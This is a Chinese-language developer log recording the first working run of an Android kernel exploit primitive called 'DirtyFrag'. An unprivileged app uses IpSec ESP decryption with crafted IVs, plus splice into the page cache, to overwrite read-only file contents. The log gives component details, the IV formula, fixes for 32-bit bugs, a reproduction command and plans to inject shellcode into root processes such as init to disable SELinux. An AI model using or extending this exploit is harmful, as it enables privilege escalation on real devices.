# DirtyFrag 首次落地：原语在 dace 上成立（2026-11-04 21:15）

## 结果

```
11-04 21:15:16.497 I GhostLockDF: sent spi=373962114 encap=55764 sender=58721 off=8192
11-04 21:15:16.748 I GhostLockDF: df-probe rc=0
    old=41414141414141414141414141414141
  after=4449525459465241472d50524f424521  ok=true
```

`after` 解出来是 `DIRTYFRAG-PROBE!` —— 我们指定的 16 字节，落在了一个**只读打开的文件的页缓存**里。
执行者是普通 app（`untrusted_app`，无 CAP_NET_ADMIN、无 root、无 Shizuku），32 位用户空间，Android 13，内核 5.15.144。

## 怎么做到的（组件全在 `work/GhostLockApp`）

1. `DirtyFrag.kt`
   - `IpSecManager.openUdpEncapsulationSocket()` + `allocateSecurityParameterIndex(127.0.0.1)`
   - `IpSecTransform.Builder(...).setEncryption(CRYPT_AES_CBC, key32)`
     `.setIpv4Encapsulation(encapSock, senderPort)` → `buildTransportModeTransform(loopback, spi)`
   - **SA 由 netd/system_server 代装**，app 只碰自己的 UDP socket ⇒ 不需要 CAP_NET_ADMIN
   - IV 在 Java 里算：`iv = AES_ECB_DEC(key, old_block) XOR desired`
     （解密是 `P = D(C) XOR IV`，令 `C = 文件当前内容` 就能把明文精确写成 desired）
2. `dirtyfrag_jni.c`：64 KiB 测试文件、偏移 8192，`vmsplice(24B 头)` + `splice(file→pipe,16B)` + `splice(pipe→udp,40B)`
   报文 = `SPI(4) | Seq(4) | IV(16) | ciphertext(16)`，ciphertext 就是文件那一页，skb 的 frag 直接指向页缓存。
3. 内核回环收到后 `esp_input()` 原地解密 → 写进页缓存。

## 两个坑（都在 32 位上）

| 现象 | 根因 | 修法 |
|---|---|---|
| `splice: EINVAL` / `n=0` | bionic 的 `splice()` 要 `off64_t*`，armeabi-v7a 的 `off_t` 是 32 位，内核读到 8 字节里 4 字节是栈垃圾 | `off64_t o = off;` |
| 探针崩 `ArrayIndexOutOfBounds length=15` | 常量写短了 1 字节 | `DIRTYFRAG-PROBE!`（恰好 16） |

第一个坑用一个静态小程序在 shell 里复现（同一份调用在 `/system/lib/libc++.so`、`/apex/.../crash_dump32` 上同样失败/成功），
比反复重建 APK 快得多。**这类"看起来像文件系统不支持"的错，先怀疑 ABI 类型。**

## 现在的边界

- 原语只对**能读到的文件**有效（页缓存），不改变磁盘上的内容，重启即清。
- 还没做的：把 shellcode 写进会被 root 进程执行到的位置。候选：
  - `init`（NEEDED libc++.so，重定位引用 `sentry` 3 处）→ 拿到 `u:r:init:s0` 的代码执行；
  - `crash_dump32`（引用 sentry 2 处）→ 可**按需触发**（崩一次 app 就拉起一次），但域权限弱。
- DFRoot 走的是"crash_dump 写 .ko → init 里 insmod"，我们未必需要模块：如果 init 域能 `setenforce 0`，
  目的（permissive + magisk）就到了，能省掉整个 LKM 和 KMI 匹配问题。

## 复现（一条命令）

```sh
adb logcat -c
adb shell am start -n io.github.ghostlock.dace/.MainActivity --ez dftest true
adb logcat -d -s GhostLockDF | grep df-probe
```
